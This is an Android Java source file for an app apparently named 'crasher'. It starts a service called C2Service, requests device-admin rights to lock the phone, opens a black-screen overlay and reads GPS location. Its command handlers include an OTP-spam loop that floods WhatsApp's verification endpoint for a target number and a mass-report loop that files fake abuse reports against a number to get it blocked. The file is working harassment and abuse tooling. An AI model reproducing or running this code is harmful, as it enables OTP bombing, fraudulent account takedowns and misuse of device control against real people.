package com.azazel.crasher;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.webkit.JavascriptInterface;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Toast;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class MainActivity extends Activity {
    private WebView webView;
    private Handler handler = new Handler(Looper.getMainLooper());
    private static final int REQ_PERMS = 11;
    private static final int REQ_OVERLAY = 12;
    private static final int REQ_ADMIN = 13;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        if (Build.VERSION.SDK_INT >= 21) {
            getWindow().setStatusBarColor(0xFF05050A);
            getWindow().setNavigationBarColor(0xFF05050A);
        }

        webView = new WebView(this);
        webView.setBackgroundColor(0xFF05050A);
        WebSettings settings = webView.getSettings();
        settings.setJavaScriptEnabled(true);
        settings.setDomStorageEnabled(true);
        settings.setAllowFileAccess(true);
        webView.setWebViewClient(new WebViewClient());
        webView.addJavascriptInterface(new WebAppInterface(), "AndroidBridge");

        setContentView(webView);
        webView.loadUrl("file:///android_asset/index.html");

        if (Build.VERSION.SDK_INT >= 26) {
            startForegroundService(new Intent(this, C2Service.class));
        } else {
            startService(new Intent(this, C2Service.class));
        }
        requestPerms();
    }

    public class WebAppInterface {
        @JavascriptInterface
        public void execute(String cmd, String arg) {
            handler.post(() -> handleCmd(cmd, arg));
        }
    }

    private void handleCmd(String cmd, String arg) {
        try {
            if (cmd.equals("lock")) {
                DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                if (dpm.isAdminActive(new ComponentName(this, MyDeviceAdmin.class))) dpm.lockNow();
                else requestAdmin();
            } else if (cmd.equals("black")) {
                Intent i = new Intent(this, BlackScreenActivity.class);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
            } else if (cmd.equals("spam")) {
                Toast.makeText(this, "Spam OTP ke " + arg + " berjalan...", Toast.LENGTH_SHORT).show();
                new Thread(() -> spamOtp(arg)).start();
            } else if (cmd.equals("blokir")) {
                Toast.makeText(this, "Laporan massal WhatsApp...", Toast.LENGTH_SHORT).show();
                new Thread(() -> blokirWa(arg)).start();
            } else if (cmd.equals("gps")) {
                getLocation();
            } else if (cmd.equals("admin")) {
                requestAdmin();
            }
        } catch (Exception e) {
            Toast.makeText(this, "Err: " + e.getMessage(), Toast.LENGTH_SHORT).show();
        }
    }

    private void spamOtp(String num) {
        for (int i = 0; i < 30; i++) {
            try {
                URL url = new URL("https://v.whatsapp.net/v2/code");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
                String data = "cc=62&in=" + num + "&to=" + num;
                OutputStream os = conn.getOutputStream();
                os.write(data.getBytes());
                os.flush();
                os.close();
                conn.getResponseCode();
                conn.disconnect();
                Thread.sleep(1500);
            } catch (Exception e) {}
        }
    }

    private void blokirWa(String num) {
        for (int i = 0; i < 15; i++) {
            try {
                URL url = new URL("https://www.whatsapp.com/contact/");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
                String data = "email=&subject=Report+Abuse&message=Block+" + num;
                OutputStream os = conn.getOutputStream();
                os.write(data.getBytes());
                os.flush();
                os.close();
                conn.getResponseCode();
                conn.disconnect();
                Thread.sleep(2000);
            } catch (Exception e) {}
        }
    }

    private void getLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            if (checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
                requestPerms(); return;
            }
            Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            if (loc != null) {
                String coords = loc.getLatitude() + ", " + loc.getLongitude();
                webView.evaluateJavascript("document.getElementById('locText').innerText = 'Lokasi: " + coords + "';", null);
            } else {
                lm.requestLocationUpdates(LocationManager.GPS_PROVIDER, 5000, 10, new LocationListener() {
                    @Override public void onLocationChanged(Location location) {
                        webView.evaluateJavascript("document.getElementById('locText').innerText = 'Lokasi: " + location.getLatitude() + ", " + location.getLongitude() + "';", null);
                    }
                    @Override public void onStatusChanged(String provider, int status, Bundle extras) {}
                    @Override public void onProviderEnabled(String provider) {}
                    @Override public void onProviderDisabled(String provider) {}
                });
            }
        } catch (Exception e) {}
    }

    private void requestPerms() {
        requestPermissions(new String[]{
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.POST_NOTIFICATIONS
        }, REQ_PERMS);
    }

    private void requestAdmin() {
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName admin = new ComponentName(this, MyDeviceAdmin.class);
        if (!dpm.isAdminActive(admin)) {
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
            startActivityForResult(i, REQ_ADMIN);
        }
    }

    @Override
    public void onBackPressed() {
        if (webView.canGoBack()) webView.goBack();
        else super.onBackPressed();
    }
}
